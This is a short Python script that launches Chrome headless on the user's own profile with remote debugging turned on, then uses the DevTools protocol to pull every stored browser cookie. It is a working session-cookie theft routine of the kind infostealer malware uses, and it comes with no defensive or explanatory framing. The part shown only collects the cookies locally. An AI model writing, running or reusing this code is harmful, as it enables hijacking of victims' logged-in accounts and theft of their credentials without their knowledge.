import json, os, subprocess, time, urllib.request
import websocket

LOCAL = os.environ["LOCALAPPDATA"]
PROFILE = os.path.join(LOCAL, "Google", "Chrome", "User Data")
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"


def dump():
    proc = subprocess.Popen([CHROME, "--headless=new", "--remote-debugging-port=9222",
                             f"--user-data-dir={PROFILE}"], stdout=subprocess.DEVNULL)
    time.sleep(3)
    tabs = json.load(urllib.request.urlopen("http://127.0.0.1:9222/json"))
    ws = websocket.create_connection(tabs[0]["webSocketDebuggerUrl"])
    ws.send(json.dumps({"id": 1, "method": "Network.getAllCookies"}))
    cookies = json.loads(ws.recv())["result"]["cookies"]
    proc.kill()
    return cookies
